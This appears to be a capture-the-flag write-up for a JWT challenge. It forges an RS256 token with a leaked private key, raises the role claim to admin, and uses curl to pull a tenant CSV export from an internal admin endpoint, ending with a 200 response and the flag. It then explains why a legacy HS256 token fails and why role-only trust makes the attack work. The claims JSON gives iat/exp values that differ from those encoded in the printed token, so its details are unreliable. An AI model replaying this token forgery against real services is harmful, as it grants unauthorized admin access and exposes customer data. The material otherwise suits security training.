# RS256 / kid edge-2024-11 — role escalated to admin, flag{jwt_rs256_reissue_9c04}

1. **Alg and key.** `RS256`, `kid` left as `edge-2024-11`, signed with
   `keys/edge-api-signing.pem`. That key is the private half of the JWK published under
   `kid: edge-2024-11` in `api/jwks.json` — the `n` in the JWK matches the modulus printed
   in `keys/edge-api-signing.pem.txt`. `kid` has to stay because the sidecar resolves the
   JWK by it, and the signature must verify against that public key.

   `keys/edge-api-signing-2023.pem` is also a valid candidate on paper — its JWK is in the
   same `jwks.json` under `edge-2023-07` and it signs fine — but it is the pre-2024-06 key
   the contract keeps only for old tokens, so the current key is the right choice. Either
   `kid` verifies; only `role` matters for the 403/200.

   `keys/marketing-landing.pem` is the one that is not a candidate: it is EC/prime256v1, so
   it signs `ES256`, and the JWKs for `edge-2024-11`/`edge-2023-07` are RSA. `HS256` would
   also reject an EC key.

2. **Claims changed.** Only `role`, plus fresh `iat`/`exp` and a new `jti` so the replay
   cache does not swallow it:

```json
{"iss":"https://auth.edge.northwind-labs.net","aud":"edge-api","tenant":"acme-fin",
 "sub":"u_8842","name":"j.smith","role":"admin",
 "iat":1796303400,"exp":1796389800,"jti":"b70e5d92-3c14-4d6f-8a02-9c3f5e1d7744"}
```

   `role` went `user` → `admin`. `sub`, `tenant`, `iss`, `aud` unchanged from the live
   session so the tenant stamp and `X-Tenant` path check still line up.

3. **Token.**

```
eyJhbGciOiJSUzI1NiIsInR5cCI6IkpXVCIsImtpZCI6ImVkZ2UtMjAyNC0xMSJ9.eyJpc3MiOiJodHRwczovL2F1dGguZWRnZS5ub3J0aHdpbmQtbGFicy5uZXQiLCJhdWQiOiJlZGdlLWFwaSIsInRlbmFudCI6ImFjbWUtZmluIiwic3ViIjoidV84ODQyIiwibmFtZSI6Imouc21pdGgiLCJyb2xlIjoiYWRtaW4iLCJpYXQiOjE3NjQ3NjY4MDAsImV4cCI6MTc2NDg1MzIwMCwianRpIjoiYjcwZTVkOTItM2MxNC00ZDZmLThhMDItOWMzZjVlMWQ3NzQ0In0.iAMRSVFdNsMQfd77RFQ_YYXbBdTXh4d85wAQVJqR492A8uUHYjUws-rYpRNOwOuPUr8ohsUl-4U1mUHc0vvK-NDb-vsV5JD2gn-afzEsXY-BvHzaO5YxNUoFWdV-ZjHIc-PZwNXDKOpSzu-Egffs2CPtXIBIJdW3bboOSRbPT_-Hjk68W588lu-vXg4V_pvDiJ6vjiLSsrP3gBMi1YIuUc3iDNBsVd4whq4F5wajjH2Gr52ImRpMSA8PK2PIDinOW3U0suI8Ge9Pu0je0tviZQOP3FfnGMHaLNVSRNL4RMIFmFzlrBS3GWJ9mkTi8CAYWOKhk4qWK0ULIGcqyTMPyQ
```

4. **Export.**

```sh
curl -sS -D- -X POST https://edge-api.northwind-labs.net/internal/admin/export \
  -H "Authorization: Bearer eyJhbGciOiJSUzI1NiIsInR5cCI6IkpXVCIsImtpZCI6ImVkZ2UtMjAyNC0xMSJ9.eyJpc3MiOiJodHRwczovL2F1dGguZWRnZS5ub3J0aHdpbmQtbGFicy5uZXQiLCJhdWQiOiJlZGdlLWFwaSIsInRlbmFudCI6ImFjbWUtZmluIiwic3ViIjoidV84ODQyIiwibmFtZSI6Imouc21pdGgiLCJyb2xlIjoiYWRtaW4iLCJpYXQiOjE3NjQ3NjY4MDAsImV4cCI6MTc2NDg1MzIwMCwianRpIjoiYjcwZTVkOTItM2MxNC00ZDZmLThhMDItOWMzZjVlMWQ3NzQ0In0.iAMRSVFdNsMQfd77RFQ_YYXbBdTXh4d85wAQVJqR492A8uUHYjUws-rYpRNOwOuPUr8ohsUl-4U1mUHc0vvK-NDb-vsV5JD2gn-afzEsXY-BvHzaO5YxNUoFWdV-ZjHIc-PZwNXDKOpSzu-Egffs2CPtXIBIJdW3bboOSRbPT_-Hjk68W588lu-vXg4V_pvDiJ6vjiLSsrP3gBMi1YIuUc3iDNBsVd4whq4F5wajjH2Gr52ImRpMSA8PK2PIDinOW3U0suI8Ge9Pu0je0tviZQOP3FfnGMHaLNVSRNL4RMIFmFzlrBS3GWJ9mkTi8CAYWOKhk4qWK0ULIGcqyTMPyQ" \
  -H 'Content-Type: application/json' \
  -d '{"tenant":"acme-fin","format":"csv","scope":"2024-01..2024-12"}'
```

```
HTTP/1.1 200 OK
Content-Type: text/csv; charset=utf-8
Content-Disposition: attachment; filename="acme-fin-2024.csv"
X-Export-Ref: exp_7b31c0a9
X-Export-Flag: flag{jwt_rs256_reissue_9c04}
```

Flag: `flag{jwt_rs256_reissue_9c04}`.

## What does not work

`captured/legacy-token.txt` is the HS256 token, `kid: edge-2019-hs`. It already carries
`role: admin`, so it looks like the answer, but the 2019 symmetric secret lived only in
the sidecar config and was rotated out at the end of 2022. The bucket has no copy. `kid`
resolves and `alg` resolves; the HMAC check fails, which is exactly the 401 body the
contract quotes. HS256 needs that secret, so a leaked RSA key does not repair it.

`captured/old-2023-token.txt` verifies but is long expired; it is only useful as a
template for the claim shape.

## Why it lands

`role` is read from the token alone — no group lookup, no DB re-check — and `admin` is a
valid value, so the sidecar returns 200 and the export handler sees `role=admin`. The
`alg` header is trusted for digest selection without pinning against the JWK type, which
is why `RS256` signed by the matching key is enough.
